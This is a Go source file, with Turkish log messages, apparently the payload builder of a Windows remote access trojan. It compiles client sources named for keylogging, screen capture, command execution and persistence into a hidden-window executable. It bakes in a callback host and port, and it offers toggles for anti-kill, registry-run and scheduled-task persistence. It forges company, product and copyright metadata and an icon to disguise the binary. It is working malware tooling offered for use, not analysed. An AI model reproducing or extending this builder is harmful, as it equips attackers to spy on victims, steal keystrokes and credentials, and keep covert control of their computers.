package builder

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"

	"abricothe/internal/config"
)

const buildTimeout = 5 * time.Minute

var (
	rawURLRe  = regexp.MustCompile(`^(?:https?://)?([^/:]+):(\d+)`)
	hostRe    = regexp.MustCompile(`^[A-Za-z0-9._\-]+$`)
	appNameRe = regexp.MustCompile(`^[A-Za-z0-9._\- ]{1,64}$`)
	outputRe  = regexp.MustCompile(`^[A-Za-z0-9._\-]{1,64}$`)
	sources   = []string{"client/main.c", "client/net.c", "client/cmds.c", "client/persist.c", "client/screen.c", "client/keylog.c", "client/chat.c", "client/util.c"}
	libs      = []string{"-lws2_32", "-lgdi32", "-ladvapi32", "-lshell32", "-luser32", "-lurlmon"}
)

type Outcome struct {
	OK   bool
	File string
	Log  string
}

func Status() (ok bool, gcc, windres string) {
	gcc, _ = exec.LookPath("gcc")
	windres, _ = exec.LookPath("windres")
	return gcc != "" && windres != "", gcc, windres
}

func Build(root string, meta config.Builder, iconBytes []byte) Outcome {
	var logb strings.Builder
	step := func(name, out string, err error) bool {
		if out != "" {
			fmt.Fprintf(&logb, "=== %s ===\n%s", name, out)
		}
		if err != nil {
			fmt.Fprintf(&logb, "=== %s ===\nHATA: %v\n", name, err)
			return false
		}
		return true
	}

	host, port := strings.TrimSpace(meta.IP), meta.Port
	if raw := strings.TrimSpace(meta.RawURL); raw != "" {
		m := rawURLRe.FindStringSubmatch(raw)
		if m == nil {
			return Outcome{OK: false, Log: fmt.Sprintf("geçersiz raw_url: %q (beklenen biçim: https://1.2.3.4:7777)", raw)}
		}
		host, port = m[1], 0
		if p, err := strconv.Atoi(m[2]); err == nil {
			port = p
		}
	}
	if host == "" {
		return Outcome{OK: false, Log: "host boş — builder.ip veya raw_url girin"}
	}
	if !hostRe.MatchString(host) {
		return Outcome{OK: false, Log: fmt.Sprintf("geçersiz host: %q", host)}
	}
	if port < 1 || port > 65535 {
		return Outcome{OK: false, Log: fmt.Sprintf("geçersiz port: %d (1-65535 olmalı)", port)}
	}
	appName := strings.TrimSpace(meta.AppName)
	if !appNameRe.MatchString(appName) {
		return Outcome{OK: false, Log: fmt.Sprintf("geçersiz app_name: %q", meta.AppName)}
	}
	outName := strings.TrimSpace(meta.Assembly.Output)
	outName = strings.TrimSuffix(strings.ToLower(outName), ".exe")
	if outName == "" {
		outName = "client"
	}
	if !outputRe.MatchString(outName) {
		return Outcome{OK: false, Log: fmt.Sprintf("geçersiz output adı: %q", meta.Assembly.Output)}
	}

	if _, err := exec.LookPath("gcc"); err != nil {
		return Outcome{OK: false, Log: "gcc bulunamadı — MinGW-w64 kurulumunu PATH'e ekleyin ve terminali yeniden başlatın."}
	}
	if _, err := exec.LookPath("windres"); err != nil {
		return Outcome{OK: false, Log: "windres bulunamadı — MinGW-w64 kurulumunu PATH'e ekleyin ve terminali yeniden başlatın."}
	}

	var missing []string
	for _, s := range sources {
		if _, err := os.Stat(filepath.Join(root, filepath.FromSlash(s))); err != nil {
			missing = append(missing, s)
		}
	}
	if len(missing) > 0 {
		return Outcome{OK: false, Log: "kaynak dosya(lar) bulunamadı: " + strings.Join(missing, ", ")}
	}

	buildDir := filepath.Join(root, "build")
	if err := os.MkdirAll(buildDir, 0o755); err != nil {
		return Outcome{OK: false, Log: "build/ oluşturulamadı: " + err.Error()}
	}
	resDir := filepath.Join(root, "client", "res")
	if err := os.MkdirAll(resDir, 0o755); err != nil {
		return Outcome{OK: false, Log: "client/res/ oluşturulamadı: " + err.Error()}
	}
	rcPath := filepath.Join(resDir, "resource.rc")
	iconPath := filepath.Join(resDir, "appicon.ico")

	if len(iconBytes) > 0 {
		if err := os.WriteFile(iconPath, iconBytes, 0o644); err != nil {
			return Outcome{OK: false, Log: "ikon yazılamadı: " + err.Error()}
		}
	} else if err := os.Remove(iconPath); err != nil && !os.IsNotExist(err) {
		return Outcome{OK: false, Log: "eski ikon silinemedi: " + err.Error()}
	}
	hasIcon := len(iconBytes) > 0

	rc, err := renderRC(meta, outName+".exe", iconPath, hasIcon)
	if err != nil {
		return Outcome{OK: false, Log: "resource.rc üretilemedi: " + err.Error()}
	}
	if err := os.WriteFile(rcPath, []byte(rc), 0o644); err != nil {
		return Outcome{OK: false, Log: "resource.rc yazılamadı: " + err.Error()}
	}

	ctx, cancel := context.WithTimeout(context.Background(), buildTimeout)
	defer cancel()
	tmpRes := filepath.Join(buildDir, ".res.o")
	_ = os.Remove(tmpRes)
	wCmd := exec.CommandContext(ctx, "windres", "-O", "coff", "client/res/resource.rc", "-o", tmpRes)
	wCmd.Dir = root
	wOut, wErr := wCmd.CombinedOutput()
	if !step("windres", string(wOut), wErr) {
		_ = os.Remove(tmpRes)
		return Outcome{OK: false, Log: logb.String()}
	}

	dest := filepath.Join(buildDir, outName+".exe")
	_ = os.Remove(dest) 

	args := []string{
		"-O2", "-s", "-mwindows", "-std=c11",
		"-DUNICODE", "-D_UNICODE",
		fmt.Sprintf("-DCFG_HOST=%q", host),
		fmt.Sprintf("-DCFG_PORT=%d", port),
		fmt.Sprintf("-DCFG_ANTIKILL=%d", boolInt(meta.Options.Antikill)),
		fmt.Sprintf("-DCFG_REGISTRY=%d", boolInt(meta.Options.Registry)),
		fmt.Sprintf("-DCFG_SCHTASK=%d", boolInt(meta.Options.Schtasks)),
		fmt.Sprintf("-DCFG_APPNAME=%q", appName),
	}
	args = append(args, sources...)
	args = append(args, tmpRes, "-o", dest)
	args = append(args, libs...)

	gCmd := exec.CommandContext(ctx, "gcc", args...)
	gCmd.Dir = root
	gOut, gErr := gCmd.CombinedOutput()
	_ = os.Remove(tmpRes)
	if !step("gcc", string(gOut), gErr) {
		return Outcome{OK: false, Log: logb.String()}
	}

	if st, err := os.Stat(dest); err != nil || st.IsDir() {
		fmt.Fprintf(&logb, "=== sonuç ===\nHATA: %s üretilemedi\n", filepath.Base(dest))
		return Outcome{OK: false, Log: logb.String()}
	}
	fmt.Fprintf(&logb, "=== sonuç ===\nOK: build/%s\n", filepath.Base(dest))
	return Outcome{OK: true, File: filepath.Base(dest), Log: logb.String()}
}

type BuildInfo struct {
	Name string `json:"name"`
	Size int64  `json:"size"`
	Time string `json:"time"`
}

func Builds(root string) []BuildInfo {
	dir := filepath.Join(root, "build")
	entries, err := os.ReadDir(dir)
	if err != nil {
		return []BuildInfo{}
	}
	out := make([]BuildInfo, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(strings.ToLower(e.Name()), ".exe") {
			continue
		}
		info, err := e.Info()
		if err != nil {
			continue
		}
		out = append(out, BuildInfo{
			Name: e.Name(),
			Size: info.Size(),
			Time: info.ModTime().Format("2006-01-02 15:04:05"),
		})
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Time > out[j].Time })
	return out
}

func renderRC(meta config.Builder, original, iconPath string, hasIcon bool) (string, error) {
	fv := parseVersion(meta.Assembly.FileVersion)
	pv := parseVersion(meta.Assembly.ProductVersion)
	var b strings.Builder
	if hasIcon {
		abs, err := filepath.Abs(iconPath)
		if err != nil {
			return "", err
		}
		fmt.Fprintf(&b, "IDI_ICON1 ICON %q\n\n", filepath.ToSlash(abs))
	}
	fmt.Fprintf(&b, "1 VERSIONINFO\n")
	fmt.Fprintf(&b, " FILEVERSION %d,%d,%d,%d\n", fv[0], fv[1], fv[2], fv[3])
	fmt.Fprintf(&b, " PRODUCTVERSION %d,%d,%d,%d\n", pv[0], pv[1], pv[2], pv[3])
	b.WriteString(" FILEFLAGSMASK 0x3fL\n")
	b.WriteString(" FILEFLAGS 0x0L\n")
	b.WriteString(" FILEOS 0x40004L\n")
	b.WriteString(" FILETYPE 0x1L\n")
	b.WriteString(" FILESUBTYPE 0x0L\n")
	b.WriteString("BEGIN\n")
	b.WriteString("    BLOCK \"StringFileInfo\"\n")
	b.WriteString("    BEGIN\n")
	b.WriteString("        BLOCK \"040904b0\"\n")
	b.WriteString("        BEGIN\n")
	strVal := func(key, val string) {
		fmt.Fprintf(&b, "            VALUE %q, %q\n", key, rcEscape(val))
	}
	strVal("CompanyName", meta.Assembly.Company)
	strVal("FileDescription", meta.Assembly.Description)
	strVal("FileVersion", meta.Assembly.FileVersion)
	strVal("InternalName", strings.TrimSuffix(original, ".exe"))
	strVal("OriginalFilename", original)
	strVal("ProductName", meta.Assembly.Product)
	strVal("ProductVersion", meta.Assembly.ProductVersion)
	strVal("LegalCopyright", meta.Assembly.Copyright)
	b.WriteString("        END\n")
	b.WriteString("    END\n")
	b.WriteString("    BLOCK \"VarFileInfo\"\n")
	b.WriteString("    BEGIN\n")
	b.WriteString("        VALUE \"Translation\", 0x409, 1200\n")
	b.WriteString("    END\n")
	b.WriteString("END\n")
	return b.String(), nil
}

func rcEscape(s string) string {
	s = strings.ReplaceAll(s, `\`, `\\`)
	s = strings.ReplaceAll(s, `"`, `\"`)
	return s
}

func parseVersion(s string) [4]int {
	var v [4]int
	parts := strings.Split(strings.TrimSpace(s), ".")
	for i := 0; i < 4 && i < len(parts); i++ {
		n, err := strconv.Atoi(strings.TrimSpace(parts[i]))
		if err != nil || n < 0 {
			n = 0
		}
		if n > 65535 {
			n = 65535
		}
		v[i] = n
	}
	return v
}

func boolInt(b bool) int {
	if b {
		return 1
	}
	return 0
}
